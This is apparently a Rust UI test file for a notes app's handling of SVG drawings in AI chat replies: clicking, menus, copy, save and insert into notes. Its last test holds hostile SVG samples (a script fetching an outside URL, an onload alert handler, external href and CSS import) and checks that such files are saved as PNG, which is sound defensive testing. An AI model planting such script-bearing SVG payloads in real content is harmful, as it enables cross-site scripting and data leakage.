//! A drawing in an answer: its click, its menu, and into a note. On a
//! temporary library; the SVG helper's stand-in is in the process.

use crate::app::Workspace;
use crate::design::color;
use crate::editor::image;
use super::saved_kind;
use crate::reply_pictures::tests::{guard, open, reply, settle};
use gpui::{Entity, Focusable, Modifiers, MouseButton, Pixels, Point, TestAppContext, VisualTestContext, point, px};
use learning_skills_core::editor::{Pos, Sel};
use learning_skills_core::{Block, BlockKind, DocId};
use std::path::Path;

const LINE: &str = r#"<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 120 60"><path d="M0 30h120" fill="none" stroke="currentColor" stroke-width="20"/></svg>"#;
const RED: &str = r##"<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 120 60"><rect width="120" height="60" fill="#ff0000"/></svg>"##;

fn fence(svg: &str) -> String {
    format!("```svg\n{svg}\n```")
}

fn bounds(what: &str, cx: &mut VisualTestContext) -> gpui::Bounds<Pixels> {
    cx.debug_bounds(Box::leak(what.to_string().into_boxed_str())).unwrap_or_else(|| panic!("{what} is shown"))
}

fn shown(what: &str, cx: &mut VisualTestContext) -> bool {
    cx.debug_bounds(Box::leak(what.to_string().into_boxed_str())).is_some()
}

fn press(at: Point<Pixels>, to: Point<Pixels>, button: MouseButton, cx: &mut VisualTestContext) {
    cx.simulate_mouse_move(at, None, Modifiers::none());
    cx.simulate_mouse_down(at, button, Modifiers::none());
    if to != at {
        cx.simulate_mouse_move(to, Some(button), Modifiers::none());
    }
    cx.simulate_mouse_up(to, button, Modifiers::none());
    settle(cx);
}

fn click(what: &str, cx: &mut VisualTestContext) {
    let at = bounds(what, cx).center();
    press(at, at, MouseButton::Left, cx);
}

fn frame(b: &Block) -> String {
    format!("picture-frame-{}", b.id.0)
}

fn menu(b: &Block, cx: &mut VisualTestContext) {
    let at = bounds(&frame(b), cx).center();
    press(at, at, MouseButton::Right, cx);
}

/// A note open with `Alpha`, the caret after it.
fn note(ws: &Entity<Workspace>, cx: &mut VisualTestContext) -> DocId {
    let id = ws.update_in(cx, |ws, window, cx| {
        let id = ws.shared.update(cx, |sh, _| {
            let id = sh.library.create_note("SYNC TEST drawing", None).unwrap();
            sh.library.get_mut(id).unwrap().blocks = learning_skills_core::format::markdown::from_markdown("Alpha\n\nOmega");
            id
        });
        ws.open(id, window, cx);
        id
    });
    cx.run_until_parked();
    ws.update(cx, |ws, cx| {
        ws.editor.update(cx, |ed, _| {
            let b = &ed.core.doc.blocks[0];
            ed.core.sel = Some(Sel::caret(Pos { block: b.id, offset: b.text.text.len() }));
        })
    });
    id
}

fn blocks_of(ws: &Entity<Workspace>, cx: &mut VisualTestContext) -> Vec<Block> {
    ws.read_with(cx, |ws, cx| ws.editor.read(cx).core.doc.blocks.clone())
}

fn pictures(blocks: &[Block]) -> Vec<String> {
    blocks.iter().filter_map(|b| if let BlockKind::Image { src, .. } = &b.kind { Some(src.clone()) } else { None }).collect()
}

fn notice(ws: &Entity<Workspace>, cx: &mut VisualTestContext) -> String {
    ws.read_with(cx, |ws, cx| ws.editor.read(cx).notice.clone()).unwrap_or_default()
}

fn field_has_keys(ws: &Entity<Workspace>, cx: &mut VisualTestContext) -> bool {
    cx.update(|window, cx| ws.read(cx).agent_field.focus_handle(cx).is_focused(window))
}

fn note_has_keys(ws: &Entity<Workspace>, cx: &mut VisualTestContext) -> bool {
    cx.update(|window, cx| ws.read(cx).editor.read(cx).focus.is_focused(window))
}

/// A click shows it large; a click or Esc closes that, and the keys are
/// where they were: in the note, not in the panel's field.
#[gpui::test]
fn a_click_shows_it_large_and_the_keys_stay(cx: &mut TestAppContext) {
    let _g = guard("act-click");
    let (ws, cx) = open(cx);
    note(&ws, cx);
    let b = reply(&ws, &format!("Here:\n\n{}", fence(LINE)), cx);
    let d = b[1].clone();
    ws.update_in(cx, |ws, window, cx| ws.refocus_editor(window, cx));
    for esc in [false, true] {
        click(&frame(&d), cx);
        let (small, large) = (bounds(&frame(&d), cx).size, bounds("viewer-picture", cx).size);
        assert!(large.width > small.width, "{small:?} {large:?}");
        assert!(!field_has_keys(&ws, cx) && !note_has_keys(&ws, cx), "the large one has them");
        if esc {
            cx.simulate_keystrokes("escape");
            settle(cx);
        } else {
            click("picture-viewer", cx);
        }
        assert!(!shown("picture-viewer", cx), "closed (Esc: {esc})");
        assert!(note_has_keys(&ws, cx) && !field_has_keys(&ws, cx), "back in the note (Esc: {esc})");
        assert!(ws.read_with(cx, |ws, _| ws.agent_open), "the panel stays");
    }
    // The keys in the field: there again after.
    ws.update_in(cx, |ws, window, cx| ws.agent_keys_to_field(window, cx));
    cx.run_until_parked();
    click(&frame(&d), cx);
    cx.simulate_keystrokes("escape");
    settle(cx);
    assert!(field_has_keys(&ws, cx));
}

/// A drag from the words over it selects, and nothing opens.
#[gpui::test]
fn a_drag_over_it_still_selects(cx: &mut TestAppContext) {
    let _g = guard("act-drag");
    let (ws, cx) = open(cx);
    let b = reply(&ws, &format!("{}\n\nAfter it.", fence(LINE)), cx);
    let from = bounds(&frame(&b[0]), cx).center();
    let to = from + point(px(30.), px(90.));
    press(from, to, MouseButton::Left, cx);
    assert!(!shown("picture-viewer", cx));
    let sel = ws.read_with(cx, |ws, cx| {
        let v = ws.reply_views.iter().max_by_key(|(i, _)| **i).unwrap().1;
        v.editor.read(cx).core.sel
    });
    assert!(sel.is_some_and(|s| !s.is_collapsed()), "{sel:?}");
}

/// Esc closes the large picture first; the AI goes on until the next Esc.
#[gpui::test]
fn esc_closes_it_before_it_stops_the_ai(cx: &mut TestAppContext) {
    use crate::{agent_panel::ClaudeEvent, chat::RunEvent};
    let _g = guard("act-esc");
    let (ws, cx) = open(cx);
    let (tx, rx) = async_channel::unbounded();
    ws.update(cx, |ws, cx| ws.chat.update(cx, |c, _| c.fake_runs.push_back(rx)));
    ws.update_in(cx, |ws, window, cx| {
        ws.set_agent_text("Draw it.", cx);
        ws.send_agent_message(window, cx);
    });
    cx.run_until_parked();
    tx.send_blocking(RunEvent::Claude(ClaudeEvent::Delta(format!("{}\n\nAnd", fence(LINE))))).unwrap();
    settle(cx);
    let d = ws.read_with(cx, |ws, cx| ws.reply_views.iter().max_by_key(|(i, _)| **i).unwrap().1.editor.read(cx).core.doc.blocks[0].clone());
    ws.update_in(cx, |ws, window, cx| ws.agent_keys_to_field(window, cx));
    cx.run_until_parked();
    click(&frame(&d), cx);
    assert!(shown("picture-viewer", cx));
    let busy = |cx: &mut VisualTestContext| ws.read_with(cx, |ws, cx| ws.chat.read(cx).agent_streaming);
    cx.simulate_keystrokes("escape");
    settle(cx);
    assert!(!shown("picture-viewer", cx) && busy(cx), "only the picture closed");
    cx.simulate_keystrokes("escape");
    settle(cx);
    assert!(!busy(cx), "then the AI");
}

/// The menu on a drawing, and elsewhere in the message the message's own.
#[gpui::test]
fn the_menu_on_a_drawing(cx: &mut TestAppContext) {
    let _g = guard("act-menu");
    let (ws, cx) = open(cx);
    let b = reply(&ws, &format!("Words first.\n\n{}", fence(RED)), cx);
    let d = b[1].clone();
    ws.update(cx, |ws, cx| {
        ws.current = None;
        cx.notify();
    });
    settle(cx);
    menu(&d, cx);
    for row in ["reply-pic-larger", "reply-pic-add", "reply-pic-copy", "reply-pic-save", "reply-pic-source"] {
        assert!(shown(row, cx), "{row}");
    }
    assert!(!shown("msg-copy-all", cx) && !shown("ctx-pic-finder", cx));
    // With no note open: grey, and it says why.
    assert_eq!(crate::design::menu::hint_shown("reply-pic-add"), Some(Some("Open a note first".into())));
    click("reply-pic-larger", cx);
    assert!(shown("picture-viewer", cx) && !shown("reply-pic-larger", cx));
    cx.simulate_keystrokes("escape");
    settle(cx);
    menu(&d, cx);
    click("reply-pic-source", cx);
    let n = ws.read_with(cx, |ws, cx| ws.reply_views.iter().max_by_key(|(i, _)| **i).unwrap().1.editor.read(cx).core.doc.blocks.len());
    assert_eq!(n, 3, "its source under it");
}

/// Copy Image is a PNG with black lines on white; Save As… is an SVG or a
/// PNG by the name's ending. Whatever the app's colours are, and never the
/// temporary file's path.
#[gpui::test]
fn what_leaves_the_panel_reads_on_white(cx: &mut TestAppContext) {
    let _g = guard("act-copy");
    let (ws, cx) = open(cx);
    let was = crate::theme::dark();
    for dark in [true, false] {
        crate::theme::set_dark(dark);
        let b = reply(&ws, &fence(LINE), cx);
        settle(cx);
        menu(&b[0], cx);
        click("reply-pic-copy", cx);
        let item = cx.read_from_clipboard().expect("copied");
        assert!(item.text().is_none_or(|t| t.is_empty()), "no path: {:?}", item.text());
        let Some(gpui::ClipboardEntry::Image(png)) = item.entries().iter().find(|e| matches!(e, gpui::ClipboardEntry::Image(_))) else { panic!("a picture") };
        assert_eq!(png.format, gpui::ImageFormat::Png);
        let img = ::image::load_from_memory(&png.bytes).unwrap().to_rgb8();
        assert_eq!(img.get_pixel(img.width() / 2, img.height() / 2).0, [0, 0, 0], "black lines");
        assert_eq!(img.get_pixel(2, 2).0, [255, 255, 255], "on white");
        let dir = crate::persistence::app_dir().join(format!("saved-{dark}"));
        std::fs::create_dir_all(&dir).unwrap();
        for (name, file) in [("a.svg", "a.svg"), ("b.png", "b.png"), ("c", "c.svg"), ("d.txt", "d.txt.svg")] {
            menu(&b[0], cx);
            click("reply-pic-save", cx);
            let to = dir.join(name);
            cx.simulate_new_path_selection(move |_| Some(to));
            settle(cx);
            let bytes = std::fs::read(dir.join(file)).unwrap_or_else(|e| panic!("{file}: {e}"));
            if file.ends_with("svg") {
                assert_eq!(bytes, LINE.as_bytes(), "as the AI wrote it");
            } else {
                assert_eq!(::image::guess_format(&bytes).unwrap(), ::image::ImageFormat::Png);
            }
        }
        // A name the save panel didn't ask about never replaces a file.
        std::fs::write(dir.join("e.svg"), "mine").unwrap();
        menu(&b[0], cx);
        click("reply-pic-save", cx);
        let to = dir.join("e");
        cx.simulate_new_path_selection(move |_| Some(to));
        settle(cx);
        assert_eq!(std::fs::read(dir.join("e.svg")).unwrap(), b"mine");
        assert!(notice(&ws, cx).starts_with("Couldn't save the picture"), "{}", notice(&ws, cx));
    }
    crate::theme::set_dark(was);
}

/// Add to Note, by the button and by the menu: a stored picture after the
/// caret's words, the source as the AI wrote it, one undo step.
#[gpui::test]
fn add_to_note_puts_a_real_picture_at_the_caret(cx: &mut TestAppContext) {
    let _g = guard("act-add");
    let (ws, cx) = open(cx);
    let id = note(&ws, cx);
    let b = reply(&ws, &fence(LINE), cx);
    for by_menu in [false, true] {
        let before = blocks_of(&ws, cx);
        if by_menu {
            menu(&b[0], cx);
            click("reply-pic-add", cx);
        } else {
            click(&format!("svg-add-{}", b[0].id.0), cx);
        }
        let after = blocks_of(&ws, cx);
        let src = pictures(&after).pop().unwrap_or_else(|| panic!("a picture: {after:?}"));
        assert!(learning_skills_store::assets::valid_name(&src).is_ok(), "a plain name: {src}");
        let file = crate::persistence::assets_dir().join(&src);
        assert_eq!(std::fs::read_to_string(&file).unwrap(), LINE, "stored as it was written");
        assert_eq!(src, image::store_svg_in(&crate::persistence::assets_dir(), LINE.as_bytes()).unwrap(), "as add_svg stores it");
        let (alpha, pic, omega) = (0, after.iter().position(|b| matches!(b.kind, BlockKind::Image { .. })).unwrap(), after.len() - 1);
        assert!(alpha < pic && pic < omega && after[omega].text.text == "Omega", "at the caret: {after:?}");
        assert_eq!(notice(&ws, cx), "Inserted at the cursor.");
        assert!(ws.read_with(cx, |ws, cx| pictures(&ws.lib(cx).get(id).unwrap().blocks).contains(&src)), "saved");
        ws.update(cx, |ws, cx| ws.editor.update(cx, |ed, _| ed.core.undo()));
        assert_eq!(pictures(&blocks_of(&ws, cx)), pictures(&before), "one undo step");
        ws.update(cx, |ws, cx| {
            ws.editor.update(cx, |ed, _| {
                let b = &ed.core.doc.blocks[0];
                ed.core.sel = Some(Sel::caret(Pos { block: b.id, offset: b.text.text.len() }));
            })
        });
    }
}

/// Insert into Note, the whole answer or a part of it: a drawing goes in
/// as a picture, once, also with its source shown; a bad one as its code.
#[gpui::test]
fn insert_into_note_puts_drawings_in_as_pictures(cx: &mut TestAppContext) {
    let _g = guard("act-insert");
    let (ws, cx) = open(cx);
    note(&ws, cx);
    let bad = "<html>no</html>";
    let b = reply(&ws, &format!("Before.\n\n{}\n\nBetween.\n\n{}\n\nAfter.", fence(LINE), fence(bad)), cx);
    settle(cx);
    let i = ws.read_with(cx, |ws, cx| ws.chat.read(cx).agent_log.len() - 1);
    let codes = |b: &[Block]| b.iter().filter(|b| matches!(b.kind, BlockKind::Code { .. })).map(|b| b.text.text.clone()).collect::<Vec<_>>();
    ws.update(cx, |ws, cx| ws.insert_reply(i, None, cx)).unwrap();
    let got = blocks_of(&ws, cx);
    assert_eq!((pictures(&got).len(), codes(&got)), (1, vec![bad.to_string()]), "{got:?}");
    ws.update(cx, |ws, cx| ws.editor.update(cx, |ed, _| ed.core.undo()));
    // Its source shown, then all of it selected.
    click(&format!("svg-source-{}", b[1].id.0), cx);
    let ed = ws.read_with(cx, |ws, _| ws.reply_views.get(&i).unwrap().editor.clone());
    ed.update(cx, |ed, cx| {
        ed.core.select_all();
        cx.notify();
    });
    settle(cx);
    let word = ed.read_with(cx, |ed, _| ed.text_cache.borrow().get(&ed.core.doc.blocks[0].id).unwrap().rects_for(0..3)[0].center());
    press(word, word, MouseButton::Right, cx);
    ws.update(cx, |ws, cx| {
        ws.editor.update(cx, |ed, _| {
            let b = &ed.core.doc.blocks[0];
            ed.core.sel = Some(Sel::caret(Pos { block: b.id, offset: b.text.text.len() }));
        })
    });
    click("msg-insert", cx);
    let got = blocks_of(&ws, cx);
    assert_eq!((pictures(&got).len(), codes(&got)), (1, vec![bad.to_string()]), "once: {got:?}");
    assert!(!got.iter().any(|b| b.text.text.contains("Not drawn") || b.text.text.contains("robora-reply")), "nothing of the app's own: {got:?}");
}

/// A library picture in an answer: the same menu without Show Source; one
/// of a locked note doesn't go in.
#[gpui::test]
fn a_library_picture_in_an_answer(cx: &mut TestAppContext) {
    let _g = guard("act-library");
    let (ws, cx) = open(cx);
    note(&ws, cx);
    let mut png = Vec::new();
    ::image::RgbaImage::from_pixel(40, 40, ::image::Rgba([9, 9, 9, 255])).write_to(&mut std::io::Cursor::new(&mut png), ::image::ImageFormat::Png).unwrap();
    let src = image::store_image(&png, "png", Some("mine")).unwrap();
    let b = reply(&ws, &format!("![a]({src})"), cx);
    menu(&b[0], cx);
    assert!(shown("reply-pic-larger", cx) && shown("reply-pic-save", cx) && !shown("reply-pic-source", cx));
    click("reply-pic-add", cx);
    assert_eq!(pictures(&blocks_of(&ws, cx)), [src]);
    // One that a locked note has: refused, and said.
    let secret = image::store_image(&png, "png", Some("secret")).unwrap();
    let locked = ws.update(cx, |ws, cx| {
        ws.shared.update(cx, |sh, _| {
            let id = sh.library.create_note("SYNC TEST locked", None).unwrap();
            sh.library.get_mut(id).unwrap().blocks = learning_skills_core::format::markdown::from_markdown(&format!("![s]({secret})"));
            crate::persistence::save_changes(&mut sh.library);
            id
        })
    });
    crate::persistence::with_conn(|c| _ = crate::ai_lock_ui::set_in(c, &[locked], true).unwrap());
    let before = blocks_of(&ws, cx);
    let done = ws.update(cx, |ws, cx| ws.add_reply_picture(&secret, cx));
    assert!(done.is_err(), "{done:?}");
    assert_eq!(blocks_of(&ws, cx), before);
}

/// With the caret in a code block, which takes only words: right after it,
/// never lost, by Add to Note and by Insert into Note.
#[gpui::test]
fn with_the_caret_in_code_it_goes_after_it(cx: &mut TestAppContext) {
    let _g = guard("act-code");
    let (ws, cx) = open(cx);
    note(&ws, cx);
    ws.update(cx, |ws, cx| {
        ws.editor.update(cx, |ed, cx| {
            ed.replace_doc(learning_skills_core::Document { blocks: learning_skills_core::format::markdown::from_markdown("```rust\nlet a = 1;\n```\n\nOmega"), ..ed.core.doc.clone() }, cx);
            let b = &ed.core.doc.blocks[0];
            assert!(matches!(b.kind, BlockKind::Code { .. }));
            ed.core.sel = Some(Sel::caret(Pos { block: b.id, offset: 3 }));
        })
    });
    let b = reply(&ws, &format!("Words.\n\n{}", fence(LINE)), cx);
    let i = ws.read_with(cx, |ws, cx| ws.chat.read(cx).agent_log.len() - 1);
    for whole in [false, true] {
        if whole {
            ws.update(cx, |ws, cx| ws.insert_reply(i, None, cx)).unwrap();
        } else {
            click(&format!("svg-add-{}", b[1].id.0), cx);
            assert_eq!(notice(&ws, cx), "Inserted after the code.");
        }
        let got = blocks_of(&ws, cx);
        assert_eq!(got[0].text.text, "let a = 1;", "the code as it was");
        assert!(matches!(got[if whole { 2 } else { 1 }].kind, BlockKind::Image { .. }), "{got:?}");
        assert_eq!(got.last().unwrap().text.text, "Omega");
        ws.update(cx, |ws, cx| ws.editor.update(cx, |ed, _| ed.core.undo()));
        assert!(pictures(&blocks_of(&ws, cx)).is_empty(), "one undo step");
    }
}

/// Refused (no caret in the note): nothing is left in the library's folder.
#[gpui::test]
fn a_refused_drawing_leaves_no_file(cx: &mut TestAppContext) {
    let _g = guard("act-refused");
    let (ws, cx) = open(cx);
    note(&ws, cx);
    let b = reply(&ws, &fence(LINE), cx);
    ws.update(cx, |ws, cx| ws.editor.update(cx, |ed, _| ed.core.sel = None));
    let src = pictures(&b).pop().unwrap();
    assert!(ws.update(cx, |ws, cx| ws.add_reply_picture(&src, cx)).is_err());
    let i = ws.read_with(cx, |ws, cx| ws.chat.read(cx).agent_log.len() - 1);
    assert!(ws.update(cx, |ws, cx| ws.insert_reply(i, None, cx)).is_err());
    let left = std::fs::read_dir(crate::persistence::assets_dir()).map(|d| d.flatten().filter(|f| f.path().extension().is_some_and(|e| e == "svg")).count()).unwrap_or(0);
    assert_eq!(left, 0);
}

/// Lines in the text's colour are drawn in the panel's, straight on it;
/// anything else keeps its white card. Other colours, Grey or Paper, light
/// or dark: drawn again, at once, also the large one that's open.
#[gpui::test]
fn a_line_drawing_takes_the_panels_colour(cx: &mut TestAppContext) {
    use crate::theme::{self, Colours, Theme};
    let _g = guard("act-ink");
    let (ws, cx) = open(cx);
    let was = (theme::theme(), theme::dark(), theme::palette());
    theme::set_theme(Theme::Floating);
    theme::set_dark(false);
    let b = reply(&ws, &format!("{}\n\n{}", fence(LINE), fence(RED)), cx);
    let mut files = std::collections::HashSet::new();
    for (set, dark) in [(Colours::Grey, false), (Colours::Paper, false), (Colours::Paper, true), (Colours::Grey, true)] {
        let what = format!("{set:?}, dark: {dark}");
        theme::set_palette(set);
        theme::set_dark(dark);
        ws.update(cx, |_, cx| cx.notify());
        settle(cx);
        let now = ws.read_with(cx, |ws, cx| ws.reply_views.iter().max_by_key(|(i, _)| **i).unwrap().1.editor.read(cx).core.doc.blocks.clone());
        let [line, red] = &pictures(&now)[..] else { panic!("{now:?}") };
        assert!(shown(&format!("line-drawing-{}", b[0].id.0), cx), "on the panel ({what})");
        assert!(!shown(&format!("line-drawing-{}", b[1].id.0), cx), "on its card ({what})");
        let c = color::page_text().to_rgb();
        let want = [c.b, c.g, c.r].map(|v| (v * 255.).round() as u8);
        let has = |file: &str| {
            let px = image::ready_bytes_for_tests(Path::new(file)).unwrap_or_else(|| panic!("drawn ({what})"));
            px.chunks(4).any(|p| p[3] == 255 && p[..3].iter().zip(want).all(|(a, b)| a.abs_diff(b) <= 1))
        };
        assert!(has(line), "in the text's colour ({what})");
        assert_eq!(Path::new(red).file_stem().unwrap().len(), 64, "one file for all colours: {red}");
        assert_eq!(&crate::reply_pictures::src_now(&pictures(&b)[0]), line, "the large one's file too ({what})");
        files.insert(line.clone());
    }
    assert_eq!(files.len(), 4, "a file for each");
    theme::set_theme(was.0);
    theme::set_dark(was.1);
    theme::set_palette(was.2);
}

/// The chat scrolled to its end (`far_reply`: what's far away isn't laid
/// out) and back to `y`.
fn away_and_back(ws: &Entity<Workspace>, y: Pixels, cx: &mut VisualTestContext) {
    let to = |y: Pixels, cx: &mut VisualTestContext| {
        ws.update(cx, |ws, cx| {
            ws.agent_follow = false;
            ws.agent_scroll.set_offset(point(px(0.), y));
            cx.notify();
        });
        cx.run_until_parked();
    };
    let end = ws.read_with(cx, |ws, _| ws.agent_scroll.max_offset().y);
    to(-end, cx);
    settle(cx);
    // One frame, no more: it's there in it.
    to(y, cx);
}

/// A drawing scrolled far away and back is there in the first frame, as
/// tall as it was, with no "Drawing…" and nothing drawn again.
#[gpui::test]
fn a_drawing_far_away_and_back_is_as_it_was(cx: &mut TestAppContext) {
    let _g = guard("act-far");
    let (ws, cx) = open(cx);
    let b = reply(&ws, &format!("Here.\n\n{}\n\n{}", fence(LINE), fence(RED)), cx);
    ws.update(cx, |ws, cx| {
        ws.chat.update(cx, |c, cx| {
            for i in 0..12 {
                c.agent_log.push(crate::agent_panel::Line::User(format!("SYNC TEST {i}")));
                c.agent_log.push(crate::agent_panel::Line::Assistant("SYNC TEST a line of an answer.\n\n".repeat(12)));
            }
            cx.notify();
        });
        cx.notify();
    });
    settle(cx);
    let place = |cx: &mut VisualTestContext| ws.read_with(cx, |ws, _| (ws.agent_scroll.offset().y, ws.agent_scroll.max_offset().y));
    // A chat that was short enough to be at its end follows what comes:
    // the drawings are the whole chat's length further up, no more or less.
    let (at, long) = place(cx);
    assert_eq!(at, -long, "at its end");
    let up: Vec<_> = [&b[1], &b[2]].map(|b| bounds(&frame(b), cx)).into();
    // To the top, and there before anything is measured.
    ws.update(cx, |ws, cx| {
        ws.agent_follow = false;
        ws.agent_scroll.set_offset(point(px(0.), px(0.)));
        cx.notify();
    });
    settle(cx);
    assert_eq!(place(cx), (px(0.), long), "at its top, and as long");
    let was: Vec<_> = [&b[1], &b[2]].map(|b| bounds(&frame(b), cx)).into();
    for (up, was) in up.iter().zip(&was) {
        assert_eq!((up.origin.y + long, up.size), (was.origin.y, was.size), "only scrolled");
    }
    let srcs = pictures(&b);
    for _ in 0..3 {
        away_and_back(&ws, px(0.), cx);
        assert_eq!(place(cx), (px(0.), long), "the chat stays at its top");
        assert_eq!([&b[1], &b[2]].map(|b| bounds(&frame(b), cx)).to_vec(), was, "its place and height");
        assert!(!shown("drawing-turns", cx) && !shown("drawing-still", cx), "no box in between");
        assert!(srcs.iter().all(|s| image::ready_bytes_for_tests(Path::new(s)).is_some()));
        assert_eq!(ws.read_with(cx, |ws, _| ws.agent_scroll.max_offset().y), long, "the chat is as long");
    }
}

/// The "Drawing…" box of an answer that's being written, too; and its
/// drawing, finished while it was far away.
#[gpui::test]
fn the_box_far_away_and_back_is_as_it_was(cx: &mut TestAppContext) {
    use crate::{agent_panel::ClaudeEvent, chat::RunEvent};
    let _g = guard("act-far-box");
    let (ws, cx) = open(cx);
    let (tx, rx) = async_channel::unbounded();
    ws.update(cx, |ws, cx| ws.chat.update(cx, |c, _| c.fake_runs.push_back(rx)));
    ws.update_in(cx, |ws, window, cx| {
        ws.set_agent_text("Draw it.", cx);
        ws.send_agent_message(window, cx);
    });
    cx.run_until_parked();
    let half = LINE.find("<path").unwrap();
    let lines = "SYNC TEST a line of an answer.\n\n".repeat(150);
    tx.send_blocking(RunEvent::Claude(ClaudeEvent::Delta(format!("{lines}```svg\n{}", &LINE[..half])))).unwrap();
    settle(cx);
    let id = ws.read_with(cx, |ws, cx| ws.reply_views.iter().max_by_key(|(i, _)| **i).unwrap().1.editor.read(cx).drawing.expect("being drawn").0.0);
    let the_box = format!("drawing-{id}");
    let top = |ws: &Entity<Workspace>, cx: &mut VisualTestContext| {
        ws.update(cx, |ws, cx| {
            ws.agent_follow = false;
            ws.agent_scroll.set_offset(point(px(0.), px(0.)));
            cx.notify();
        });
        settle(cx);
    };
    let end = |ws: &Entity<Workspace>, cx: &mut VisualTestContext| {
        ws.update(cx, |ws, cx| {
            let y = ws.agent_scroll.max_offset().y;
            ws.agent_scroll.set_offset(point(px(0.), -y));
            cx.notify();
        });
        cx.run_until_parked();
    };
    let was = bounds(&the_box, cx).size;
    top(&ws, cx);
    end(&ws, cx);
    assert_eq!(bounds(&the_box, cx).size, was);
    top(&ws, cx);
    tx.send_blocking(RunEvent::Claude(ClaudeEvent::Delta(format!("{}\n```\n\nDone.", &LINE[half..])))).unwrap();
    settle(cx);
    end(&ws, cx);
    let d = ws.read_with(cx, |ws, cx| {
        let ed = ws.reply_views.iter().max_by_key(|(i, _)| **i).unwrap().1.editor.read(cx);
        ed.core.doc.blocks.iter().find(|b| matches!(b.kind, BlockKind::Image { .. })).cloned().expect("a drawing")
    });
    assert_eq!(bounds(&frame(&d), cx).size, was, "in its place");
    assert!(!shown(&the_box, cx));
}

/// A saved SVG opens in a browser: one with a script, a web address or a
/// press handler in it is saved as a PNG, whatever name he gives it.
#[gpui::test]
fn a_drawing_that_could_do_something_is_saved_as_a_png(cx: &mut TestAppContext) {
    let _g = guard("act-save-hostile");
    let (ws, cx) = open(cx);
    assert_eq!(saved_kind(LINE), "svg");
    for (i, bad) in [
        r#"<script>fetch("https://example.com/?q=words")</script>"#,
        r#"<image href="https://example.com/a.png" width="9" height="9"/>"#,
        r#"<rect width="9" height="9" onload="alert(1)"/>"#,
        r#"<style>@import url("https://example.com/a.css");</style>"#,
    ]
    .into_iter()
    .enumerate()
    {
        let svg = LINE.replace("</svg>", &format!("{bad}</svg>"));
        assert_eq!(saved_kind(&svg), "png", "{bad}");
        let b = reply(&ws, &fence(&svg), cx);
        settle(cx);
        let dir = crate::persistence::app_dir().join(format!("hostile-{i}"));
        std::fs::create_dir_all(&dir).unwrap();
        for (name, file) in [("a.svg", "a.svg.png"), ("b.png", "b.png")] {
            menu(&b[0], cx);
            click("reply-pic-save", cx);
            let to = dir.join(name);
            cx.simulate_new_path_selection(move |_| Some(to));
            settle(cx);
            let bytes = std::fs::read(dir.join(file)).unwrap_or_else(|e| panic!("{bad}, {file}: {e}"));
            assert_eq!(::image::guess_format(&bytes).unwrap(), ::image::ImageFormat::Png);
        }
        assert!(!dir.join("a.svg").exists());
    }
}
